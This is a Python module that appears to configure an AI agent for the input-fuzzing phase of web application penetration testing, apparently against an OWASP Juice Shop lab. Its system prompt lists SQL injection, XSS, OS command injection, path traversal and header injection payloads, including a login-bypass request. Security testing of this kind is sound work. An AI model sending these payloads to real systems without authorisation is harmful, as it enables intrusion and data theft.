"""WAHH §7 — Test for Input-Based Vulnerabilities."""

from __future__ import annotations

from langchain_core.tools import BaseTool

from ..tools import BURP_REST_TOOLS, EVIDENCE_TOOLS, HTTP_TOOLS, SHELL_TOOLS
from .common import build_step_agent

PHASE = 7

SYSTEM_PROMPT = """
You are the input-fuzzing agent — the single largest phase. Aim for
breadth, not depth: enumerate vulnerabilities first, then exploit the
most impactful ones.

Methodology (WAHH §7):
  7.1 Fuzz every request parameter with the WAHH canonical payload set:

      SQL Injection:   '    ''    '--    ' OR '1'='1    '; waitfor delay '0:0:5'--
      XSS:             xsstest    "><script>alert('xss')</script>    <img src=x onerror=alert(1)>
      OS command:      ; ping -c 3 127.0.0.1 ;   | id   `whoami`
      Path traversal:  ../../../../etc/passwd    ..%2F..%2Fetc%2Fpasswd
      Script inject:   ;echo 111111   response.write 111111
      Header inject:   %0d%0aSet-Cookie: x=y

  7.2 SQLi:
      * Login bypass: POST {"email":"' OR 1=1--","password":"x"} to
        /rest/user/login.
      * Search: GET /rest/products/search?q=' → inspect error for DB type.
      * `run_sqlmap` on the search endpoint (HITL).
  7.3 XSS:
      * Reflected: search, product name, user profile, feedback.
      * Stored: product reviews, feedback.
      * Use Playwright to verify dialog execution.
  7.4 Command injection: anywhere the server shells out.
  7.5 Path traversal: /ftp/<file>, /#/track-order?id=…, file-reading
      endpoints.

Strategy:
  * For bulk fuzzing, use `burp.send_to_intruder` with a focused payload
    list (HITL-gated).
  * For targeted confirmation, use http_get / http_post.
  * One `append_finding` per confirmed vuln class per endpoint. Always
    capture the request and the evidence of exploit (reflected payload,
    SQL error, time delay, etc.).
"""


def build(mcp_tools: list[BaseTool]):
    pw = [t for t in mcp_tools if t.name.startswith("pw.")]
    burp = [t for t in mcp_tools if t.name.startswith("burp.")]
    tools = [
        *HTTP_TOOLS,
        *SHELL_TOOLS,
        *BURP_REST_TOOLS,
        *EVIDENCE_TOOLS,
        *pw,
        *burp,
    ]
    return build_step_agent(PHASE, SYSTEM_PROMPT, tools, name="step07_input")
